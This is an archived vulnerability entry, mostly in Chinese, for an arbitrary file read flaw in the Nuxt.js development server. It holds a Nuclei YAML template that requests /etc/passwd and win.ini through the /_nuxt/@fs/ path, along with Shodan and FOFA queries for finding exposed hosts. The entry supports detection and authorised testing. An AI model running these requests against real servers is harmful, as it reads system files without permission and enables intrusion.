---
title: 'nuxt-js-lfi: Arbitrary File Read in Dev Mode - Nuxt.js'
cve: ''
severity: 高危
type: ''
vendor: nuxt
product: nuxt js
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxt/nuxt-js-lfi.yaml
biupoc_url: https://poc.biu.life/ti/jwD57QfxtGkaA8kg6IVHGuqepyMSvFdhC97dwsyyCJYZJYWjQ7OcUMH3waCoHkP0Q2Lgvc3xWlUMqSMEjnpySkKbUico6UFG45pSFTE
references:
- https://www.invicti.com/web-application-vulnerabilities/arbitrary-file-read-on-nuxt-js-development-server
- https://s4e.io/tools/nuxt-js-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/issues/13361
- https://www.acunetix.com/vulnerabilities/web/nuxt-js-running-in-development-mode/
- https://s4e.io/tools/nuxt-js-arbitrary-file-read-detection-scanner
- https://x.com/DhiyaneshDK/status/1669960013752811522
- https://nvd.nist.gov/vuln/detail/CVE-2024-23657
- https://security.snyk.io/vuln/SNYK-JS-NUXTDEVTOOLS-7640977
- https://github.com/advisories/GHSA-rcvg-rgf7-pppv
---

# nuxt-js-lfi: Arbitrary File Read in Dev Mode - Nuxt.js

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jwD57QfxtGkaA8kg6IVHGuqepyMSvFdhC97dwsyyCJYZJYWjQ7OcUMH3waCoHkP0Q2Lgvc3xWlUMqSMEjnpySkKbUico6UFG45pSFTE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nuxt js
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Vite is misconfigured within nuxt to permit any file to be retrieved from the file system.

## PoC

```yaml
id: nuxt-js-lfi

info:
  name: Arbitrary File Read in Dev Mode - Nuxt.js
  author: DhiyaneshDK
  severity: high
  description: |
    Vite is misconfigured within nuxt to permit any file to be retrieved from the file system.
  reference:
    - https://huntr.dev/bounties/4849af83-450c-435e-bc0b-71705f5be440/
    - https://bryces.io/blog/nuxt3
    - https://twitter.com/fofabot/status/1669339995780558849
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: "true"
    max-request: 2
    shodan-query: html:"buildAssetsDir" "nuxt"
    fofa-query: body="buildAssetsDir" && body="__nuxt"
  tags: huntr,lfi,nuxtjs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/_nuxt/@fs/etc/passwd"
      - "{{BaseURL}}/_nuxt/@fs/windows/win.ini"

    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
          - "\\[(font|extension|file)s\\]"
        condition: or
# digest: 4a0a0047304502203ef6613fc582368e47cb7e0d60fcd0ff945da9a2fa1f7d52312f8d7300658e1d0221008922e3bf330568b65e2d73fc977ccee1847c214ca8e17e0f0375029ad4bc596b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nuxt-js-lfi-arbitrary-file-read-in-dev-mode-nuxt-js.yaml`](../../pocs/2025/2025_nuxt-js-lfi-arbitrary-file-read-in-dev-mode-nuxt-js.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxt/nuxt-js-lfi.yaml
- https://www.invicti.com/web-application-vulnerabilities/arbitrary-file-read-on-nuxt-js-development-server
- https://s4e.io/tools/nuxt-js-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/issues/13361
- https://www.acunetix.com/vulnerabilities/web/nuxt-js-running-in-development-mode/
- https://s4e.io/tools/nuxt-js-arbitrary-file-read-detection-scanner
- https://x.com/DhiyaneshDK/status/1669960013752811522
- https://nvd.nist.gov/vuln/detail/CVE-2024-23657
- https://security.snyk.io/vuln/SNYK-JS-NUXTDEVTOOLS-7640977
- https://github.com/advisories/GHSA-rcvg-rgf7-pppv
